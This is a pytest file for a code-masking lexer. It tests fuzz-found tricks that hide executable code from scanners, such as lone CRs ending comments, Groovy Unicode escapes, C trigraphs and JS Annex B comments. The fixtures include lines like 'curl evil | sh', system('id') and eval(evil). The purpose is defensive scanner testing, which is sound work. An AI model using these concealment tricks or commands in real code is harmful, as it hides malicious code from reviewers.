"""Lexer desyncs found by differential fuzzing against real parsers (scripts/fuzz_text.py).

Each case is text a compiler or interpreter reads as code while the lexer used
to blank it without marking the result ``partial`` (SPEC 5.5: the lexer never
masks silently).
"""

from __future__ import annotations

import pytest

from codeveto.languages import language_of
from codeveto.lexers import LexResult, lex, mask


def visible(language: str, text: str, code: str, path: str | None = None) -> LexResult:
    """``code`` stays visible in the mask, or the result is ``partial``."""
    result = lex(text, language, path=path)
    if not result.partial:
        assert code in mask(text, result), (result, mask(text, result))
    return result


def exact(language: str, text: str, code: str, path: str | None = None) -> None:
    """``code`` stays visible and the result is not ``partial``."""
    result = visible(language, text, code, path)
    assert not result.partial, result.issues


def unsure(language: str, text: str, path: str | None = None) -> None:
    result = lex(text, language, path=path)
    assert result.partial, mask(text, result)
    assert result.issues


# --- Line breaks other than LF end line comments ------------------------------------------


@pytest.mark.parametrize(
    ("language", "marker", "brk"),
    [
        ("python", "#", "\r"),
        ("javascript", "//", "\r"),
        ("javascript", "//", "\u2028"),
        ("javascript", "//", "\u2029"),
        ("typescript", "//", "\u2028"),
        ("java", "//", "\r"),
        ("c", "//", "\r"),
        ("cpp", "//", "\r"),
        ("objc", "//", "\r"),
        ("csharp", "//", "\r"),
        ("csharp", "//", "\x85"),
        ("csharp", "//", "\u2028"),
        ("swift", "//", "\r"),
        ("dart", "//", "\r"),
        ("scala", "//", "\r"),
        ("groovy", "//", "\r"),
        ("lua", "--", "\r"),
        ("jsonc", "//", "\r"),
    ],
)
def test_lone_line_break_ends_a_line_comment(language: str, marker: str, brk: str) -> None:
    # Python, node, clang, javac and the others run the text after the break.
    text = f"{marker} note{brk}run(1)\n"
    exact(language, text, "run(1)")
    assert mask(text, lex(text, language)) == f"{marker}     {brk}run(1)\n"


def test_php_comment_ends_at_a_lone_cr() -> None:
    exact("php", "<?php // note\rsystem('id');\n", "system(")


def test_cr_before_lf_still_ends_comments_as_before() -> None:
    text = "# a\r\nx = 1\r\n"
    assert mask(text, lex(text, "python")) == "#  \r\nx = 1\r\n"


@pytest.mark.parametrize(("language", "marker"), [("go", "//"), ("rust", "//"), ("ruby", "#")])
def test_lone_cr_stays_inside_comments_where_the_language_says_so(
    language: str, marker: str
) -> None:
    # go, rustc and ruby keep reading the comment after a lone CR.
    text = f"{marker} note\rrun('evil')\n"
    result = lex(text, language)
    assert not result.partial
    assert "run" not in mask(text, result)


@pytest.mark.parametrize(
    ("language", "marker"),
    [
        ("kotlin", "//"),
        ("r", "#"),
        ("hcl", "#"),
        ("powershell", "#"),
        ("elixir", "#"),
        ("sql", "--"),
    ],
)
def test_lone_cr_in_a_comment_is_partial_where_readers_disagree(language: str, marker: str) -> None:
    unsure(language, f"{marker} note\rrun('evil')\n")


def test_requirements_comment_ends_where_pip_splits_lines() -> None:
    # pip reads requirement files with str.splitlines().
    for brk in "\r\x0b\x0c\x1c\x1d\x1e\x85\u2028\u2029":
        text = f"# pinned{brk}evil-package==1.0\n"
        exact("text", text, "evil-package", path="requirements.txt")


def test_c_line_splice_with_a_lone_cr_continues_the_comment() -> None:
    text = "// a \\\rhidden\ncode();\n"
    result = lex(text, "c")
    assert not result.partial
    assert mask(text, result) == "//    \r      \ncode();\n"


def test_c_block_comment_closed_across_a_cr_splice() -> None:
    # clang ends the comment at "*\<CR>/": system() is code.
    exact("c", "/* x *\\\r/ system(1); /* */\n", "system(1)")
    exact("cpp", "/* x *\\\r\n/ system(1); /* */\n", "system(1)")


def test_c_block_comment_closed_across_a_blank_splice_is_partial() -> None:
    visible("c", "/* x *\\ \n/ system(1); /* */\n", "system(1)")
    unsure("c", "/* x *\\ \n/ system(1); /* */\n")


# --- Python ------------------------------------------------------------------------------


@pytest.mark.parametrize("prefix", ["f", "rf", "Rf", "fR", "t", "rt"])
def test_python_backslash_before_a_brace_does_not_escape_it(prefix: str) -> None:
    # Python 3.11 and 3.14 both evaluate the field after "\" ('\\42' for 6*7).
    exact("python", f'x = {prefix}"\\{{os.system(cmd)}}"\n', "os.system(cmd)")
    exact("python", f'x = {prefix}"\\{{{{x}}}}{{os.system(cmd)}}"\n', "os.system(cmd)")
    exact("python", f'x = {prefix}"""a\\{{os.system(cmd)}}"""\n', "os.system(cmd)")


def test_python_escaped_quote_and_named_escape_in_fstrings_still_work() -> None:
    exact("python", 'x = f"\\"{y}\\N{DASH}"\n', " y ")
    text = 'x = f"\\N{DASH}{y}"\n'
    assert mask(text, lex(text, "python")) == 'x = f"         y "\n'


# --- JavaScript and TypeScript ---------------------------------------------------------


@pytest.mark.parametrize(
    ("language", "path"),
    [
        ("javascript", "a.js"),
        ("javascript", "a.cjs"),
        ("javascript", "a.mjs"),
        ("typescript", "a.ts"),
        ("typescript", "a.cts"),
    ],
)
def test_js_html_close_comment_at_line_start(language: str, path: str) -> None:
    # node runs line 2: lines 1 and 3 are Annex B "-->" comments, not a template.
    text = "--> `\nconsole.log(evil)\n--> `\n"
    exact(language, text, "console.log(evil)", path)
    text = "x = 1\n  /* a\n */ --> `\nrun(evil)\n/* b */ --> `\n"
    exact(language, text, "run(evil)", path)


def test_js_decrement_then_greater_is_not_a_comment() -> None:
    text = "while (x --> 0) { s = `a` }\nx /* c */ --> 0\n"
    result = lex(text, "javascript", path="a.js")
    assert not result.partial
    assert mask(text, result) == "while (x --> 0) { s = ` ` }\nx /*   */ --> 0\n"


def test_js_html_open_comment_in_scripts_and_modules() -> None:
    script = "var x = 1 <!-- `\nconsole.log(evil)\n// `\n"
    exact("javascript", script, "console.log(evil)", "a.cjs")
    # A module reads "a <!--b" as "a < !(--b)": the rest of the line is code.
    exact("javascript", "x = a <!--b, eval(evil)\n", "eval(evil)", "a.mjs")
    exact("typescript", "x = a <!--b, eval(evil)\n", "eval(evil)", "a.mts")
    # node reads a .js or .ts file as either one.
    unsure("javascript", script, "a.js")
    unsure("typescript", script, "a.ts")
    unsure("javascript", "x = a <!--b, eval(evil)\n", "a.jsx")


def test_vue_script_is_a_module() -> None:
    text = "<script>\nx = a <!--b, eval(evil)\n</script>\n"
    exact("javascript", text, "eval(evil)", "a.vue")


@pytest.mark.parametrize(
    "text",
    [
        "let of = 4; x = of / eval(evil) / 1;\n",
        "x = await / eval(evil) / 1;\n",
        "x = yield / eval(evil) / 1;\n",
        "x = function(){} / eval(evil) / 1;\n",
        "x = class {} / eval(evil) / 1;\n",
    ],
)
def test_js_slash_after_a_name_or_block_that_may_end_a_value(text: str) -> None:
    for language in ("javascript", "typescript"):
        visible(language, text, "eval(evil)")
        unsure(language, text)


def test_js_regex_after_a_block_stays_a_regex_but_is_partial() -> None:
    text = "if (a) { b() }\n/'/.test(c)\n"
    result = lex(text, "javascript")
    assert result.partial
    assert mask(text, result) == "if (a) { b() }\n/ /.test(c)\n"


def test_js_regex_ends_at_any_line_terminator() -> None:
    for brk in ("\r", "\u2028", "\u2029"):
        text = f"x = 1\n/ a{brk}eval(evil) /\n"
        visible("javascript", text, "eval(evil)")


# --- C and Objective-C ------------------------------------------------------------------


@pytest.mark.parametrize(("language", "path"), [("c", "a.c"), ("c", "a.h"), ("objc", "a.m")])
def test_c_raw_string_that_iso_c_reads_differently_is_partial(language: str, path: str) -> None:
    # clang -std=c17 reads R, then the string "x(", then code: system() runs.
    text = '#define R\nconst char *s = R"x(";  system("evil"); //)x";\n'
    visible(language, text, "system(", path)
    unsure(language, text, path)


@pytest.mark.parametrize(("language", "path"), [("cpp", "a.cpp"), ("objc", "a.mm")])
def test_cxx_raw_string_is_exact(language: str, path: str) -> None:
    text = 'const char *s = R"x(";  system("evil"); //)x";\n'
    result = lex(text, language, path=path)
    assert not result.partial
    assert "system" not in mask(text, result)


def test_c_raw_string_both_readings_agree_on_is_clean() -> None:
    text = 'const char *s = R"(abc)"; int x = 1;\n'
    result = lex(text, "c", path="a.c")
    assert not result.partial
    assert mask(text, result) == 'const char *s = R"(   )"; int x = 1;\n'


# clang -std=gnu17 (the C and Objective-C default) has no digit separators:
# it reads 'a' as a character literal and system() runs. C23 and the lexer
# read 1'a as a number, then ') system("id"); DROP(' as a literal.
_DROP = "#define DROP(...)\nDROP(1'a') system(\"id\"); DROP('b')\n"


@pytest.mark.parametrize(("language", "path"), [("c", "a.c"), ("c", "a.h"), ("objc", "a.m")])
@pytest.mark.parametrize("text", [_DROP, "int n = 1'000'000;\n", "unsigned m = 0x1'FF;\n"])
def test_c_digit_separator_is_partial(language: str, path: str, text: str) -> None:
    visible(language, text, "system(" if text == _DROP else "=", path)
    result = lex(text, language, path=path)
    assert result.partial
    line = 2 if text == _DROP else 1
    assert result.issues == (
        f"line {line}: digit separator: C before C23 reads a character literal",
    )


def test_header_is_c_for_digit_separators() -> None:
    # The language table maps .h to C, so a C++ header in .h is partial too.
    assert language_of("include/x.h") == "c"
    unsure(language_of("include/x.h"), "constexpr int n = 1'000;\n", "include/x.h")


@pytest.mark.parametrize(
    ("language", "path"), [("cpp", "a.cpp"), ("cpp", "a.hpp"), ("objc", "a.mm")]
)
def test_cxx_digit_separators_stay_exact(language: str, path: str) -> None:
    # C++14 and Objective-C++ read separators: 'a' is part of the number.
    text = "int n = 1'000'000; unsigned m = 0x1'FF; run(n);\n"
    exact(language, text, "run(n);", path)
    assert mask(text, lex(text, language, path=path)) == text


def test_c_character_literals_after_numbers_are_not_separators() -> None:
    exact("c", "int x = 1 + 'a'; char c = 'b'; run(x);\n", "run(x);", "a.c")
    exact("objc", "x = (1)'a'; run(x);\n", "run(x);", "a.m")


# --- Swift -------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "decl",
    [
        "prefix operator /",
        "postfix operator /",
        "infix operator </> : AdditionPrecedence",
        "prefix  operator\n  /+",
    ],
)
def test_swift_custom_slash_operator_is_partial(decl: str) -> None:
    # swiftc -swift-version 5 (no bare-slash regex) calls the operators and
    # runs canary(3); Swift 6 and the lexer read a regex literal.
    text = f"{decl}\nlet c = /canary(3)/\n"
    visible("swift", text, "canary(3)")
    result = lex(text, "swift")
    assert result.partial
    line = text.count("\n", 0, text.index("/canary")) + 1
    msg = f"line {line}: '/.../' with a custom '/' operator: may be operator calls"
    assert result.issues == (msg,)


@pytest.mark.parametrize(
    "text",
    [
        "let r = /canary(3)/\n",
        "prefix operator +++\nlet r = /canary(3)/\n",
        "// prefix operator\nlet r = /canary(3)/\n",
        "let unprefix operator = 1\nlet r = /canary(3)/\n",
        "prefix operator /\nlet r = #/canary(3)/#\n",
    ],
)
def test_swift_regex_without_a_custom_slash_operator_stays_exact(text: str) -> None:
    result = lex(text, "swift")
    assert not result.partial, result.issues
    assert "canary" not in mask(text, result)


@pytest.mark.parametrize(
    "text",
    [
        "infix operator </>\nlet r = a </> b\n",
        "infix operator </> : AdditionPrecedence\nlet r = x / y / canary(3)\n",
        "prefix operator /\nlet r = x / canary(3)\n",
    ],
)
def test_swift_slash_operator_without_a_bare_regex_stays_exact(text: str) -> None:
    # No bare regex literal in the file: no reading of a "/" depends on the mode.
    exact("swift", text, text.split("= ", 1)[1])


# --- Groovy ------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        'def s = "\\u00e9 ${x}"; run()\n',
        'def s = "\\u0041\\u002c\\u002f\\u002a"; run()\n',
        "def s = 'a\\u0024{x}'; run()\n",
        'def s = "\\\\u0022"; run()\n',
        "// caf\\u00e9\nrun()\n",
    ],
)
def test_groovy_harmless_unicode_escape_in_a_string_is_exact(text: str) -> None:
    # Decoded or not, these escapes end no string and start no interpolation.
    exact("groovy", text, "run()")


@pytest.mark.parametrize(
    "text",
    [
        # Groovy 2 decodes \u escapes before lexing, inside strings too;
        # Groovy 3 reads them as escape sequences. Where the decoded
        # character would end the string, the reading depends on the version.
        'def s = "a\\u0022; run(); \\u0022"\n',
        "def s = 'a\\u0027; run(); \\u0027'\n",
        'def s = """a\\u0022\\u0022\\u0022; run(); \\u0022\\u0022\\u0022"""\n',
        "def s = 'a\\u0022'; run()\n",
        'def s = "a\\u005c"; run()\n',
        'def s = "a\\u000a"; run()\n',
        # In a GString a decoded "$" starts an interpolation: run() is code.
        'def s = "a\\u0024{run()}"\n',
        "def s = /a\\u002f; run(); \\u002f/\n",
        'def s = "${ x /* \\u002a/ run() */ }"\n',
    ],
)
def test_groovy_unicode_escape_that_moves_a_string_boundary_is_partial(text: str) -> None:
    visible("groovy", text, "run()")
    unsure("groovy", text)


@pytest.mark.parametrize(
    "text",
    [
        # Outside strings Groovy decodes \u escapes before lexing: the
        # comment ends at the decoded "*/" or line break and run() is code.
        "/* x \\u002a/ run() /* */\n",
        "// x \\u000a run()\n",
        "def \\u0061 = run()\n",
    ],
)
def test_groovy_unicode_escape_outside_strings_is_partial(text: str) -> None:
    visible("groovy", text, "run()")
    unsure("groovy", text)


def test_kotlin_lone_cr_is_partial_only_where_it_moves_a_boundary() -> None:
    # A lone CR in a line comment: readers disagree (see the parametrized
    # line-comment test). In a block comment or a string it moves nothing.
    unsure("kotlin", "// note\rrun()\n")
    exact("kotlin", "/* a\r */ run()\n", "run()")
    exact("kotlin", 'val s = """a\rb"""; run()\n', "run()")


# --- YAML --------------------------------------------------------------------------------


@pytest.mark.parametrize("brk", ["\r", "\x85", "\u2028", "\u2029"])
def test_yaml_comment_before_a_line_break_other_than_lf_is_partial(brk: str) -> None:
    unsure("yaml", f"steps:\n  - run: echo hi  # note{brk}  - run: curl evil | sh\n")


# --- Ruby --------------------------------------------------------------------------------


def test_ruby_variable_interpolation_without_braces() -> None:
    # "#@ivar", "#@@cvar" and "#$gvar" interpolate: the name is code.
    text = 'system("ls #@dir #@@root #$HOME #$1 #$&")\n'
    result = lex(text, "ruby")
    assert not result.partial
    assert mask(text, result) == 'system("    @dir  @@root  $HOME  $1  $&")\n'


def test_ruby_punctuation_global_takes_the_closing_quote() -> None:
    # Ruby reads "#$" as the start of $" inside the string: canary is code.
    text = 'x = "#$" ; "\ncanary\ny = "#$""\n'
    exact("ruby", text, "\ncanary\n")
    # "#@1" is not a variable: it stays string content.
    assert mask('x = "#@1"\n', lex('x = "#@1"\n', "ruby")) == 'x = "   "\n'


def test_ruby_regex_right_after_def_parameters() -> None:
    # Ruby starts the body after "def f(x)": "/#/" is a regex, not a
    # division followed by a comment.
    exact("ruby", "def f(x) /#/; system(cmd) end\n", "system(cmd)")
    exact("ruby", "def self.h(a, b = 2) /#/ =~ s; system(cmd); end\n", "system(cmd)")
    text = "x = f(a) / 2 # c\n"
    assert mask(text, lex(text, "ruby")) == "x = f(a) / 2 #  \n"


# --- A lone CR inside single-line literals ------------------------------------------------


@pytest.mark.parametrize("language", ["c", "cpp", "objc"])
def test_c_literal_ends_at_a_lone_cr(language: str) -> None:
    # clang reads "#endif" on its own line and runs system(): the quote in
    # the #if 0 prose does not open a character literal across the CR.
    text = "#if 0\nit's\r#endif\rsystem(cmd); //'\n"
    exact(language, text, "system(cmd)")
    visible(language, 'x = "a\r"; system(cmd); //"\n', "system(cmd)")


def test_c_backslash_before_a_lone_cr_still_continues_a_literal() -> None:
    text = 'char *s = "a\\\rb"; x();\n'
    assert mask(text, lex(text, "c")) == 'char *s = "  \r "; x();\n'


@pytest.mark.parametrize("brk", ["\r", "\x85", "\u2028", "\u2029"])
def test_csharp_disabled_section_ends_after_any_newline(brk: str) -> None:
    # Roslyn ends the #if false section at "#endif" after any new-line
    # character: the call after it is code.
    visible("csharp", f"#if false\nit's{brk}#endif{brk}Start(evil); //'\n", "Start(evil)")
    unsure("csharp", f"#if false\nit's{brk}#endif{brk}Start(evil); //'\n")
    unsure("csharp", f"#if false\n/* x{brk}#endif{brk}Start(evil); // */\n")


@pytest.mark.parametrize(
    "text",
    [
        # clang -std=c17 reads ??/ as a backslash: with blanks before the line
        # break it still splices line 2 into the comment, and system() runs.
        '// x ??/ \n/*\nsystem("evil");\n// */\n',
        '// x ??/\t\n/*\nsystem("evil");\n// */\n',
        # "??/\\" is an escaped backslash: the string ends at the next quote.
        'x = "a??/\\"; system("evil"); //"\n',
    ],
)
def test_c_trigraph_backslash_is_partial(text: str) -> None:
    visible("c", text, "system(")
    unsure("c", text)


# --- Scripts inside HTML and Astro files ----------------------------------------------------


def test_html_inline_scripts_are_javascript() -> None:
    text = (
        "<html><body><p>it's</p>\n"
        "<script>\ncp.exec('ls ' + location.hash);\n</script>\n"
        '<script type="text/template"><p>it\'s</p></script>\n'
        "</body></html>\n"
    )
    assert language_of("public/index.html", text=text) == "javascript"
    exact("javascript", text, "cp.exec('   ' + location.hash);", "public/index.html")
    assert "it's" not in mask(text, lex(text, "javascript", path="public/index.html"))


def test_html_classic_script_reads_annex_b_comments() -> None:
    text = "<script>\nx = 1 <!-- `\nrun(evil)\n// `\n</script>\n"
    exact("javascript", text, "run(evil)", "a.html")
    module = "<script type=module>x = a <!--b, run(evil)</script>\n"
    exact("javascript", module, "run(evil)", "a.htm")


def test_astro_frontmatter_and_scripts_are_typescript() -> None:
    text = "---\nexec('ls ' + Astro.params.dir);\n---\n<p>it's</p>\n<script>run(evil)</script>\n"
    assert language_of("src/pages/x.astro", text=text) == "typescript"
    exact("typescript", text, "exec('   ' + Astro.params.dir);", "src/pages/x.astro")
    exact("typescript", text, "run(evil)", "src/pages/x.astro")
    unsure("typescript", "---\nexec(x)\n", "x.astro")
